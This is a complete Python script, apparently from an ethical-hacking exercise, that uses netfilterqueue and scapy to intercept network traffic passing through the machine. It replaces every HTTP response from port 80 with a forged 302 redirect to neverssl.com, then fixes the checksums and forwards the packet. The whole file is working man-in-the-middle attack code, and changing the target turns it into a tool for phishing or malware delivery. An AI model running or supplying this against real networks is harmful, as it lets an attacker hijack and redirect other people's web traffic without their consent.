#!/usr/bin/env python
import netfilterqueue
import scapy.all as scapy
import re


def set_load(packet, load):
    packet[scapy.Raw].load = load
    del packet[scapy.IP].len
    del packet[scapy.IP].chksum
    del packet[scapy.TCP].chksum
    return packet

def process_packet(packet):
    scapy_packet = scapy.IP(packet.get_payload())

    if scapy_packet.haslayer(scapy.TCP) and scapy_packet.haslayer(scapy.Raw):
        # Intercept server → client responses
        if scapy_packet[scapy.TCP].sport == 80:
            print("[+] Intercepted HTTP response")

            redirect_response = (
                b"HTTP/1.1 302 Found\r\n"
                b"Location: http://www.neverssl.com\r\n"
                b"Content-Length: 0\r\n"
                b"Connection: close\r\n"
                b"\r\n"
            )

            # Replace payload
            new_packet = set_load(scapy_packet, redirect_response)

            packet.set_payload(bytes(new_packet))

    packet.accept()




queue = netfilterqueue.NetfilterQueue()
queue.bind(0, process_packet)
queue.run()
